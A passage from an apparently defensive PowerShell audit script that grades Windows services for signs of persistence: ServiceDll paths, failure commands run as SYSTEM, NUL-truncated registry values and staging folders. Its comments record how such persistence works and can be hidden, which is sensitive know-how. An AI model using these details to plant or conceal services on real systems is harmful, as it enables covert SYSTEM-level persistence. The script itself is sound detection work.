    if ($m.Groups[2].Success -and -not (Test-Same (Get-AsciiFold ([string]$m.Groups[2].Value)) (Get-AsciiFold $Name))) { return '' }
    return [string]$m.Groups[1].Value
}

# PURE. The DLL a Windows service host loads for a service (its ServiceDll):
# a shared svchost.exe, or lsass.exe, which hosts five services the same way
# (measured on Windows Server 2025: EFS, KeyIso, LocalKdc, Netlogon,
# VaultSvc). The host runs in the Windows folder as Microsoft's own program,
# so its line says nothing: what runs is this DLL. [OK] only for a row of
# $script:ServiceDllKnown -- that place, signed "Microsoft Windows", built
# under the row's name. Another DLL signed "Microsoft Windows" in System32
# is listed, not cleared. Anything else is named: these hosts load Windows'
# own service DLLs. $Via names the host as the line shows it.
function Get-ServiceDllGrade {
    param([string]$Label, [string]$Tail, [string]$Via, [string]$Dll, [string]$DllKind, [scriptblock]$Probe, [scriptblock]$DriveKind,
          [string]$SystemRoot, [string]$SystemDrive, [string]$Shown, [hashtable]$MachineEnv)
    $tech = '(T1543.003)'
    $via = Get-CleanText $Via
    $raw = ([string]$Dll).Trim(' ', "`t", "`r", "`n")
    # The host reads the value only up to its first NUL: grade that part.
    $cut = Split-AtNul $raw
    if ($cut.Cut) {
        $g = Get-ServiceDllGrade -Label $Label -Tail $Tail -Via $Via -Dll ([string]$cut.Head) -DllKind $DllKind -Probe $Probe -DriveKind $DriveKind -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $Shown -MachineEnv $MachineEnv
        return (Get-NulCutGrade -Cut $cut -G $g -Lf "$Label ServiceDll" -Tech $tech)
    }
    if ($raw.Length -eq 0) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label runs in Windows' service host ($via) but names no ServiceDll, so the host has nothing of its own to load for it -- read the service by hand: $Shown $tech." } }
    if (-not (Test-InList ([string]$DllKind) @('String', 'ExpandString'))) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label names a ServiceDll stored as $(Get-CleanText $DllKind), not as text -- read it by hand: $Shown $tech." } }
    if ((Test-Same ([string]$DllKind) 'String') -and $raw.Contains('%')) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label names a ServiceDll that is plain text (REG_SZ) holding a %variable% ($(Get-CleanText $raw)): which file the host loads is not something this check can tell -- read it by hand $tech." } }
    $x = $raw
    if (Test-Same ([string]$DllKind) 'ExpandString') {
        $ex = Expand-WithTable $raw $MachineEnv
        if (@($ex.Unknown).Count -gt 0) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label names a ServiceDll holding a variable the machine's environment does not define (or defines twice): $(Get-CleanText (Get-VarShown ([string]@($ex.Unknown)[0]))) -- which file the host loads is not something this check can tell -- read it by hand: $(Get-CleanText $raw) $tech." } }
        $x = [string]$ex.Text
        if ($x.Contains('%')) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label names a ServiceDll that still holds a % once the machine's variables are filled in: which file the host loads is not something this check can tell -- read it by hand: $(Get-CleanText $raw) $tech." } }
    }
    $xs = Get-CleanText $x
    if ($x -cmatch '[\x00-\x1F\x7F]') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label names a ServiceDll holding a control character: $xs $tech." } }
    # (File, for the when-line, is set only for a plain local file that is
    # there: what the door refused is never opened by anything after it.)
    if (Test-StagingText $x) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $Label has Windows' service host ($via) load a DLL from a staging path ($xs) ${Tail} $tech" } }
    $f = Get-FileFacts $x $Probe $DriveKind
    $dp = Get-CleanText ([string]$f.RealPath)
    if ($f.State -eq 'notlocal' -or $f.State -eq 'reparse') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label has $via load $dp, which is not a plain file on a local fixed drive, or runs through a link -- not opened by this audit; what is there is loaded ${Tail} $tech." } }
    $lf0 = ''
    if (Test-InList ([string]$f.State) @('signed', 'unsigned', 'unverified', 'unread')) { $lf0 = $x }
    if (Test-StagingText ([string]$f.RealPath)) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = $lf0; Line = "[CRITICAL] $Label has Windows' service host ($via) load a DLL from a staging path ($dp) ${Tail} $tech" } }
    if ($f.State -eq 'absent') {
        if (Test-AdminOnlyPath ([string]$f.RealPath) $SystemRoot) { return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $Label names $dp for $via, which is not on disk -- a stale entry under a folder that by its name only an administrator can write (its permissions were not read): the host's attempt fails and nothing runs." } }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label names $dp for $via, a file that is not there, in a folder a standard user may be able to write to: a DLL placed there later is loaded ${Tail} $tech." }
    }
    if ($f.State -eq 'dir') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Label names a folder ($dp) where $via needs a DLL -- read it by hand $tech." } }
    if ($f.State -eq 'unread') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $x; Line = "[WARNING] $Label has $via load $dp, which could not be read ($(Get-CleanText ([string]$f.Why))) -- not graded $tech." } }
    if ($f.State -ne 'signed') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $x; Line = "[WARNING] $Label has Windows' service host ($via) load $dp, which is not validly signed ($(Get-CleanText ([string]$f.Status))), ${Tail} $tech." } }
    $cn = Get-CleanText ([string]$f.CN)
    if (-not (Test-AdminOnlyPath ([string]$f.RealPath) $SystemRoot)) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $x; Line = "[WARNING] $Label has $via load $dp (signed by $cn) from a folder a standard user may be able to write to ${Tail}: anyone who can write there can replace it $tech." } }
    if (-not (Test-Same ([string]$f.CN) 'Microsoft Windows')) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $x; Line = "[WARNING] $Label has Windows' service host ($via) load $dp, signed by $cn ${Tail}: that host loads Windows' own service DLLs, so check that this is software you installed $tech." } }
    $built = Get-BuiltName $f
    foreach ($kr in $script:ServiceDllKnown) {
        if (-not (Test-KnownRowPath ([string]$f.RealPath) ([string]$kr.Rel) $SystemRoot $SystemDrive)) { continue }
        if ($built.Length -gt 0 -and (Test-Same $built (Get-AsciiFold ([string]$kr.Orig)))) { return @{ Sev = 'OK'; Tier = 'known'; File = $x; Line = "[OK] ${Label}: $dp (signed by Microsoft Windows), loaded by $via" } }
    }
    # Under System32 or SysWOW64 (its spool\drivers\<architecture> and
    # inetsrv folders included): listed. Anywhere else, a Windows file moved.
    $dq = Get-AsciiFold (Get-NormalWinPath ([string]$f.RealPath))
    $wr = (Get-AsciiFold $SystemRoot).TrimEnd('\')
    if ((Test-Starts $dq ($wr + '\system32\')) -or (Test-Starts $dq ($wr + '\syswow64\'))) { return @{ Sev = 'OK'; Tier = 'listed'; File = $x; Line = "[INFO] $Label has $via load $dp (signed by Microsoft Windows, under System32), but not a service DLL this check has on record for a clean Windows: listed, not cleared." } }
    return @{ Sev = 'WARNING'; Tier = 'raised'; File = $x; Line = "[WARNING] $Label has $via load $dp (signed by Microsoft Windows) from outside System32, a Windows file moved from where Windows keeps it ${Tail} $tech." }
}

# PURE. The services the live half read from HKLM\SYSTEM\CurrentControlSet\
# Services. $Services: @( @{ Name; State = ok|denied|unreadable; Error; Type
# (-1 when absent); Start (-1 when absent); Image; ImageKind; Dll; DllKind }
# ). $Groups: the Svchost key's groups, @{ <group, A-Z folded> = @(service
# names, folded) }; $GroupsRead says whether that key could be read. Drivers
# are left to the driver audit and counted; a key with no Type holds no
# service (a performance-counter registration) and is counted. A per-user
# instance (<template>_<suffix>) running its template's own line is graded
# under its template. Each other service is graded by Get-StubGrade with the
# services' words and table, or -- Windows' shared host -- by the DLL it has
# svchost load.
# PURE. A service's failure command (FailureCommand): the program the
# service manager starts when the service fails, if one of its failure
# actions says so (type 3, "run a program"). Microsoft: handed to
# CreateProcess, and run "under the same account as the service" -- for most
# services, SYSTEM. Graded by the same judgement as what the service runs
# (owner's rules, 2026-12-21):
#   - ARMED (a failure action runs it, one of an undocumented kind may, or
#     the actions could not be read): graded in full, CRITICAL kept;
#   - not armed: Windows' own measured texts are [OK]; anything the
#     judgement would raise is a WARNING (nothing runs it today, but someone
#     wrote it there), and the rest is [INFO], listed.
# A %variable% is read by hand, and graded as the machine's variables fill
# it in as well, the worse standing. Measured (2026-12-21, Windows Server
# 2025, a crashing throwaway service): the service manager does NOT fill in
# a variable in the command -- `%SystemRoot%\System32\cmd.exe ...` failed
# with event 7032, file not found, and the full path ran -- and the command
# runs as SYSTEM with the service manager's environment from boot (a machine
# variable set after boot was not in it). So as the program a variable names
# nothing that runs, but a host the command starts fills in its arguments
# from that environment; grading the filled-in line keeps that case at its
# full grade. $null when there is no command to grade.
function Get-FailureCommandGrade {
    param([string]$Name, [string]$Label, [string]$Text, [string]$Kind, [string]$FaState, [object[]]$FaTypes, [string]$FaWhy, [scriptblock]$Probe, [scriptblock]$DriveKind,
          [scriptblock]$Which, [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '', [bool]$PathSafe = $false, [string]$PathWhy = '', [hashtable]$MachineEnv = @{})
    if ($Kind.Length -eq 0) { return $null }
    if ($SystemDrive.Length -eq 0) { $SystemDrive = $SystemRoot.Substring(0, 2) }
    $tech = '(T1543.003)'
    $armed = $false; $why = ''
    # Only "no FailureActions value at all" runs nothing for certain; any
    # state but a read list of actions is "could not be read".
    if (Test-Same $FaState 'ok') {
        foreach ($t in @($FaTypes)) {
            # (Compared as given, never cast: the reader hands a wide number.)
            if ($t -eq 3) { $armed = $true }
            elseif ($t -eq 0 -or $t -eq 1 -or $t -eq 2) { }
            # Kind 4 was measured on the Task Scheduler's own service only.
            elseif ($t -eq 4 -and (Test-Same (Get-AsciiFold $Name) 'schedule')) { }
            else { $armed = $true; $why = " One of its failure actions is of a kind Windows does not document ($t), so whether it runs this command is not known." }
        }
    } elseif (-not (Test-Same $FaState 'absent')) { $armed = $true; $why = " Its failure actions could not be read ($(Get-CleanText $FaWhy)), so whether one runs this command is not known." }
    $raw = [string]$Text
    $shown = Get-CleanText $raw
    $lf = "$Label failure command"
    $tail = "when the service fails, as the service's own account"
    if (-not $armed) {
        $nf = Get-AsciiFold $Name
        foreach ($k in $script:FailureCmdUnarmedKnown) {
            if ((Test-Same $nf ([string]$k[0])) -and (Test-Same $raw ([string]$k[1])) -and (Test-Same $Kind 'String')) {
                return @{ Sev = 'OK'; Tier = 'known'; File = ''; Line = "[OK] $lf is Windows' own text ($shown), and none of its failure actions runs it (measured on a clean Windows)." }
            }
        }
        $lf = "$Label failure command (no failure action runs it today)"
        $tail = "if a failure action is set to run it, as the service's own account"
    }
    $x = $null
    if (Test-Same $Kind 'Unreadable') {
        # The reader could not read the value at all: say so, with what it
        # was told, never as a registry type that does not exist.
        $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf could not be read ($(Get-CleanText $raw)) -- read it by hand $tech." }
    } elseif (-not (Test-InList $Kind @('String', 'ExpandString'))) {
        $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf is stored as $(Get-CleanText $Kind), not as text -- read it by hand $tech." }
    } elseif ($raw.Trim(' ', "`t").Length -eq 0) {
        return $null
    } elseif ($raw.Contains('%')) {
        # Read by hand whatever it says -- and graded as the machine's
        # variables would fill it in, too, so a variable can never lower a
        # command's grade: the worse of the two is the verdict.
        $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf holds a %variable%: the service manager does not fill one in (measured: it looks for the program as written), but a program it starts -- cmd /c, a script host -- fills in what it is handed from the service's environment -- read it by hand: $shown $tech." }
        # Graded even when part of it cannot be filled in (an argument such
        # as the snap-in's own %1% fail count, a lone '%', a name the machine
        # does not define): what the machine does not fill in is left as
        # written, and a '%' left over can never lower the grade. FilledIn
        # tells the grade not to fill in the rest from THIS process's
        # environment, where the auditing account's variables override the
        # machine's, and Windows starts a service with the machine's. The
        # '%' itself stays: it is a legal character in a path, and the disk
        # lookup (which turns a short 8.3 folder name into the long one a
        # staging test reads) must still see the path as written.
        $ex = Expand-WithTable $raw $MachineEnv
        $exAll = (@($ex.Unknown).Count -eq 0 -and -not ([string]$ex.Text).Contains('%'))
        $exText = [string]$ex.Text
        $exSay = "Filled in from the machine's variables: "
        if (-not $exAll) { $exSay = "Filled in from the machine's variables where it can be, the rest left as written (never filled in from this account): " }
        $src = @{ Label = $lf; Tail = $tail; Tech = $tech; None = 'no failure command'; Use = 'failure command'; OnRecord = 'a clean Windows'
                  Known = @(); PerUserOk = $false; MsListed = $true; ProfileRoot = ''; SwitchesOnly = $true; WinListed = $true; SearchPathSafe = $PathSafe; SearchPathWhy = $PathWhy; FilledIn = $true }
        $y = Get-StubGrade -Component $Name -Stub $exText -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown (Get-CleanText $exText) -Source $src
        if ($y -is [hashtable]) {
            $ms = Get-MaxSev 'WARNING' ([string]$y.Sev)
            $x = @{ Sev = $ms; Tier = 'raised'; File = [string]$y.File; Line = ("[$ms] $lf holds a %variable%: the service manager does not fill one in (measured: it looks for the program as written), but a program it starts -- cmd /c, a script host -- fills in what it is handed from the service's environment -- read it by hand: $shown $tech. " + $exSay + ([string]$y.Line -creplace '^\[[A-Z]+\] ', '')) }
        }
    } else {
        $src = @{ Label = $lf; Tail = $tail; Tech = $tech; None = 'no failure command'; Use = 'failure command'; OnRecord = 'a clean Windows'
                  Known = @(); PerUserOk = $false; MsListed = $true; ProfileRoot = ''; SwitchesOnly = $true; WinListed = $true; SearchPathSafe = $PathSafe; SearchPathWhy = $PathWhy }
        $x = Get-StubGrade -Component $Name -Stub $raw -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $shown -Source $src
    }
    if (-not ($x -is [hashtable])) { return $x }
    if ($why.Length -gt 0) { $x = @{ Sev = [string]$x.Sev; Tier = [string]$x.Tier; File = [string]$x.File; Line = ([string]$x.Line + $why) } }
    # Not armed: nothing runs it today, so the worst it is, is a WARNING.
    if (-not $armed -and (Test-Same ([string]$x.Sev) 'CRITICAL')) {
        $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = [string]$x.File; Line = ('[WARNING] ' + ([string]$x.Line -creplace '^\[[A-Z]+\] ', '')) }
    }
    return $x
}
function Get-ServiceReport {
    param([object[]]$Services, [hashtable]$Groups, [bool]$GroupsRead = $true, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which,
          [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '', [bool]$Elevated = $true, [hashtable]$MachineEnv)
    if ($SystemDrive.Length -eq 0) { $SystemDrive = $SystemRoot.Substring(0, 2) }
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $deferred = 0; $n = 0; $drivers = 0; $noType = 0; $inst = 0
    $tiers = @{ known = 0; listed = 0 }
    $fcN = 0; $fcTiers = @{ known = 0; listed = 0 }
    $hits = New-Object System.Collections.Generic.List[object]
    $pkgDeferred = New-Object System.Collections.Generic.List[string]
    if (-not $GroupsRead) {
        $lines.Add("[WARNING] Service check NOT performed in full -- the svchost group list (HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost) could not be read, so whether each shared-host service belongs to its group was not checked (T1543.003).")
        $gap = 'WARNING'
    }
    # svchost.exe itself must be Windows' own: every shared-host service is
    # graded by its DLL only while it is.
    $svch = Join-WinPath (Join-WinPath $SystemRoot 'System32') 'svchost.exe'
    $hf = Get-FileFacts $svch $Probe $DriveKind
    $svchostOk = ((Test-Same ([string]$hf.State) 'signed') -and (Test-Same ([string]$hf.CN) 'Microsoft Windows') -and (Test-Same (Get-BuiltName $hf) 'svchost.exe'))
    $lsassPath = Get-AsciiFold (Get-NormalWinPath (Join-WinPath (Join-WinPath $SystemRoot 'System32') 'lsass.exe'))
    $svchPath = Get-AsciiFold (Get-NormalWinPath $svch)
    # Every folder on the machine's search path an administrator's? (A
    # relative entry, a share or a %variable% counts as not: what it names
    # depends on more than this check reads.)
    # (A search path that was not read is not a safe one.)
    $pathSafe = $true; $pathWhy = ''
    if (([string]$MachineEnv['path']).Trim(' ', "`t", ';').Length -eq 0) { $pathSafe = $false; $pathWhy = '' }
    foreach ($pd in @(([string](Expand-WithTable ([string]$MachineEnv['path']) $MachineEnv).Text) -csplit ';')) {
        $pdt = $pd.Trim(' ', "`t", '"')
        if ($pdt.Length -eq 0) { continue }
        if (-not (Test-AdminFolder $pdt $SystemRoot) -and $pathSafe) { $pathSafe = $false; $pathWhy = $pdt }
    }
    # Per-user service templates (a user service, 0x40, that is not itself
    # an instance, 0x80), graded below like any service: an instance is
    # counted under one only.
    $images = @{}
    foreach ($e in @($Services)) {
        if ($null -eq $e -or -not (Test-Same ([string]$e.State) 'ok') -or -not (Test-Same ([string]$e.TypeKind) 'DWord')) { continue }
        $tt = [int]$e.Type
        if (($tt -band 64) -ne 0 -and ($tt -band 128) -eq 0 -and ($tt -band 15) -eq 0) { $images[(Get-AsciiFold ([string]$e.Name))] = [string]$e.Image }
    }
    foreach ($e in @($Services)) {
        if ($null -eq $e) { continue }
        $name = (Get-CleanText ([string]$e.Name)).Replace("'", '')
        if ($name.Length -gt 120) { $name = $name.Substring(0, 120) + '...' }
        if (-not (Test-Same ([string]$e.State) 'ok')) {
            if ((Test-Same ([string]$e.State) 'denied') -and -not $Elevated) { $deferred++; continue }
            $lines.Add("[WARNING] Service check NOT performed for '$name' -- its key could not be read ($(Get-CleanText ([string]$e.Error))), so what it starts would go unseen (T1543.003).")
            $gap = 'WARNING'; continue
        }
        $label = "Service '$name'"
        # The failure command first, for every key: every `continue` below
        # is about the service's own line (a driver, a key with no Type, a
        # per-user instance graded under its template), never this one.
        $fcg = $null
        try { $fcg = Get-FailureCommandGrade -Name ([string]$e.Name) -Label "Service '$name'" -Text ([string]$e.FcText) -Kind ([string]$e.FcKind) -FaState ([string]$e.FaState) -FaTypes @($e.FaTypes) -FaWhy ([string]$e.FaWhy) -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -PathSafe $pathSafe -PathWhy $pathWhy -MachineEnv $MachineEnv }
        catch { $fcg = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] Service '$name' failure command could not be graded -- this check failed on it ($(Get-CleanText (Get-OneLine ([string]$_.Exception.Message)))); read it by hand (T1543.003)." } }
        if ($fcg -is [hashtable]) {
            $fcN++
            if (([string]$fcg.Line).Length -eq 0 -or -not (Test-InList ([string]$fcg.Sev) @('OK', 'WARNING', 'CRITICAL'))) { $fcg = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] Service '$name' failure command could not be graded -- this check gave no verdict on it; read it by hand (T1543.003)." } }
            $lines.Add([string]$fcg.Line)
            if ($fcg.Sev -ne 'OK') { $sev = Get-MaxSev $sev $fcg.Sev; $hits.Add(@{ Name = [string]$e.Name; File = [string]$fcg.File }) }
            else { $fcTiers[[string]$fcg.Tier] = [int]$fcTiers[[string]$fcg.Tier] + 1 }
        }
        # A Type stored as something other than a number is not one the
        # service manager reads the usual way: named, never counted away.
        $tkind = [string]$e.TypeKind
        if ($tkind.Length -gt 0 -and -not (Test-Same $tkind 'DWord')) {
            $n++
            $lines.Add("[WARNING] $label stores its Type as $(Get-CleanText $tkind), not as a number -- read the service by hand (T1543.003).")
            $sev = Get-MaxSev $sev 'WARNING'; $hits.Add(@{ Name = [string]$e.Name; File = '' }); continue
        }
        $t = [int]$e.Type
        if ($t -le 0) { $noType++; continue }
        if (($t -band 15) -ne 0 -and ($t -band 240) -eq 0) { $drivers++; continue }
        # A per-user instance runs its template's line, written out, and
        # carries no DLL of its own (measured). One that does is graded.
        if (($t -band 192) -eq 192 -and ([string]$e.DllKind).Length -eq 0) {
            $cut = Get-LastIndexOf ([string]$e.Name) '_'
            # (Windows' suffix is the logon session's, in hex: _bb7bf.)
            if ($cut -gt 0 -and ([string]$e.Name).Substring($cut + 1) -cmatch '^[0-9a-fA-F]{3,16}\z') {
                $tk = Get-AsciiFold (([string]$e.Name).Substring(0, $cut))
                if ((Test-InList $tk @($images.Keys)) -and (Test-Same (Get-AsciiFold ([string](Expand-WithTable ([string]$images[$tk]) $MachineEnv).Text)) (Get-AsciiFold ([string](Expand-WithTable ([string]$e.Image) $MachineEnv).Text)))) { $inst++; continue }
            }
        }
        $n++
        $st = [int]$e.Start
        $tail = 'when Windows starts'
        if ($st -eq 3) { $tail = 'when a program asks Windows to start it' }
        if ($st -eq 4) { $tail = 'only if it is switched back on (it is disabled now)' }
        $raw = [string]$e.Image
        # The service manager reads ImagePath only up to its first NUL
        # (measured): every check below reads that part, and what is hidden
        # after it is said on the line at the end.
        $imgCut = Split-AtNul $raw
        if ($imgCut.Cut) { $raw = [string]$imgCut.Head }
        $kind = [string]$e.ImageKind
        if ($kind.Length -eq 0) { $kind = 'String' }
        $shown = Get-CleanText $raw
        $leftPct = $false
        # (Asked of the text as stored, before an NT form is rewritten.)
        $pct = $raw.Contains('%')
        $unk = @()
        if (Test-Same $kind 'ExpandString') {
            $ex = Expand-WithTable $raw $MachineEnv
            $unk = @($ex.Unknown)
            # (A % left after the machine's variables would be filled in by
            # anything downstream from THIS process's environment.)
            if ($unk.Count -eq 0 -and ([string]$ex.Text).Contains('%')) { $leftPct = $true }
            if ($unk.Count -eq 0 -and -not $leftPct) { $raw = [string]$ex.Text }
        }
        # An NT-form path (\SystemRoot\..., \??\...) is how a DRIVER is named;
        # what the service manager starts for a Win32 service named that way
        # is not measured, and C:\SystemRoot is a folder a standard user can
        # create. Named, never rewritten into the Windows folder.
        $f0 = Get-AsciiFold $raw.Trim(' ', "`t", '"')
        $ntForm = (Test-Starts $f0 '\systemroot\') -or (Test-Starts $f0 '\??\')
        $x = $null; $fault = ''
        # (The kind first: a value that is not text reads as empty text.)
        if (-not (Test-InList $kind @('String', 'ExpandString'))) {
            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label stores what it runs as $(Get-CleanText $kind), not as text -- read it by hand (T1543.003)." }
        } elseif ($raw.Trim(' ', "`t").Length -eq 0) {
            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names no program to run: read the service by hand (T1543.003)." }
        } elseif ((Test-Same $kind 'String') -and $pct) {
            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label is a plain-text value (REG_SZ) holding a %variable%: what it starts $tail is not something this check can tell -- read it by hand: $shown (T1543.003)." }
        } elseif ($leftPct) {
            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label still holds a % once the machine's variables are filled in: what it starts $tail is not something this check can tell -- read it by hand: $shown (T1543.003)." }
        } elseif ($ntForm) {
            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names its program in the form Windows uses for drivers ($shown): what the service manager starts for a service written that way is not something this check can tell -- read it by hand (T1543.003)." }
        } elseif ($unk.Count -gt 0) {
            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names a variable the machine's environment does not define (or defines twice): $(Get-CleanText (Get-VarShown ([string]$unk[0]))) -- what it starts $tail is not something this check can tell -- read it by hand: $shown (T1543.003)." }
        } else {
            $grp = ''
            try { $grp = Get-SvchostGroup $raw ([string]$e.Name) $SystemRoot } catch { $grp = ''; $fault = Get-OneLine ([string]$_.Exception.Message) }
            # A svchost.exe that is not Windows' own: the line is graded as
            # that program, never by the DLL it would load.
            if (-not $svchostOk) { $grp = '' }
            # A per-user instance is listed in its group under its template's
            # name (measured); anything else under its own.
            $gname = Get-AsciiFold ([string]$e.Name)
            $icut = Get-LastIndexOf ([string]$e.Name) '_'
            if (($t -band 192) -eq 192 -and $icut -gt 0) { $gname = Get-AsciiFold (([string]$e.Name).Substring(0, $icut)) }
            if ($grp.Length -gt 0) {
                $gk = Get-AsciiFold $grp
                if ($GroupsRead -and -not (Test-InList $gk @($Groups.Keys))) {
                    $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label runs in Windows' shared service host under a group Windows does not define ($(Get-CleanText $grp)) -- read it by hand: $shown (T1543.003)." }
                } elseif ($GroupsRead -and -not (Test-InList $gname @($Groups[$gk]))) {
                    $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names the svchost group $(Get-CleanText $grp), whose list in the Svchost key does not include it -- read it by hand: $shown (T1543.003)." }
                } else {
                    try { $x = Get-ServiceDllGrade -Label $label -Tail $tail -Via "svchost.exe -k $grp" -Dll ([string]$e.Dll) -DllKind ([string]$e.DllKind) -Probe $Probe -DriveKind $DriveKind -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $shown -MachineEnv $MachineEnv }
                    catch { $x = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
                }
            } else {
                $src = @{ Label = $label; Tail = $tail; Tech = '(T1543.003)'; None = 'no service'; Use = 'service use'; OnRecord = 'a clean Windows'
                          Known = $script:ServiceKnown; PerUserOk = $false; MsListed = $true; ProfileRoot = ''; SwitchesOnly = $true; WinListed = $true; SearchPathSafe = $pathSafe; SearchPathWhy = $pathWhy }
                try { $x = Get-StubGrade -Component $name -Stub $raw -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $shown -Source $src }
                catch { $x = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
                # lsass.exe hosts services by ServiceDll too: its line is
                # Windows' own, and the DLL it is told to load is graded as
                # well. The worse of the two is the verdict; both are said
                # when both are raised.
                # (SamSs runs in lsass with no ServiceDll: lsass's own service.
                # The program is compared as Windows reads it, so .\ or a
                # doubled backslash cannot keep the DLL from being graded; and
                # a svchost.exe line not in Windows' form has its DLL graded
                # too, beside the line's own verdict.)
                $prog = Get-AsciiFold (Get-NormalWinPath (Get-FirstToken $raw))
                $hostName = ''
                if (Test-Same $prog $lsassPath) { $hostName = 'lsass.exe' } elseif (Test-Same $prog $svchPath) { $hostName = 'svchost.exe' }
                if (($x -is [hashtable]) -and ([string]$e.DllKind).Length -gt 0 -and $hostName.Length -gt 0) {
                    $y = $null
                    try { $y = Get-ServiceDllGrade -Label $label -Tail $tail -Via $hostName -Dll ([string]$e.Dll) -DllKind ([string]$e.DllKind) -Probe $Probe -DriveKind $DriveKind -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $shown -MachineEnv $MachineEnv }
                    catch { $y = $null; $x = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
                    if (($x -is [hashtable]) -and ($y -is [hashtable])) {
                        # Both raised: both said, under the worse severity,
                        # with the DLL's file for the when-line. Otherwise the
                        # raised one, or (both clean) the DLL's own line.
                        if ([string]$x.Sev -ne 'OK' -and [string]$y.Sev -ne 'OK') {
                            $ms = Get-MaxSev ([string]$x.Sev) ([string]$y.Sev)
                            $fx = [string]$y.File; if ($fx.Length -eq 0) { $fx = [string]$x.File }
                            $x = @{ Sev = $ms; Tier = 'raised'; File = $fx; Line = ("[$ms] " + ([string]$x.Line -creplace '^\[[A-Z]+\] ', '') + ' ' + [string]$y.Line) }
                        }
                        elseif ([string]$x.Sev -eq 'OK') { $x = $y }
                    }
                }
            }
        }
        # A fault inside this check must never read as a clean line, or as no
        # line: it is named on the service it happened on.
        if (-not ($x -is [hashtable]) -or ([string]$x.Line).Length -eq 0 -or -not (Test-InList ([string]$x.Sev) @('OK', 'WARNING', 'CRITICAL'))) {
            if ($fault.Length -eq 0) { $fault = 'it gave no verdict' }
            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label could not be graded -- this check failed on it ($(Get-CleanText $fault)); read the service by hand (T1543.003)." }
        }
        if ($imgCut.Cut) { $x = Get-NulCutGrade -Cut $imgCut -G $x -Lf $label -Tech '(T1543.003)' }
        # Two different ServiceDlls (under Parameters and on the service key):
        # which one a host loads is not measured. The service's own line is
        # graded as above; both DLLs are graded too and said beside it, under
        # the worst severity, so a staging DLL in either keeps its CRITICAL.
        $twoDll = $false
        if (([string]$e.DllKeyKind).Length -gt 0 -and -not (Test-SameDll ([string]$e.Dll) ([string]$e.DllKind) ([string]$e.DllKey) ([string]$e.DllKeyKind) $MachineEnv)) {
            $twoDll = $true
            $sv2 = Get-MaxSev 'WARNING' ([string]$x.Sev); $more = ''; $f2 = ''
            foreach ($pair in @(@([string]$e.Dll, [string]$e.DllKind), @([string]$e.DllKey, [string]$e.DllKeyKind))) {
                $g = $null; $gf = ''
                try { $g = Get-ServiceDllGrade -Label $label -Tail $tail -Via 'its host' -Dll ([string]$pair[0]) -DllKind ([string]$pair[1]) -Probe $Probe -DriveKind $DriveKind -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $shown -MachineEnv $MachineEnv } catch { $g = $null; $gf = Get-OneLine ([string]$_.Exception.Message) }
                if (-not ($g -is [hashtable])) { $more = $more + " The DLL $(Get-CleanText ([string]$pair[0])) could not be graded ($(Get-CleanText $gf))."; continue }
                if ([string]$g.Sev -ne 'OK') { $sv2 = Get-MaxSev $sv2 ([string]$g.Sev); if (-not ([string]$x.Line).Contains(([string]$g.Line).Substring((Get-IndexOf ([string]$g.Line) ' ') + 1))) { $more = $more + ' ' + [string]$g.Line }; if ($f2.Length -eq 0) { $f2 = [string]$g.File } }
            }
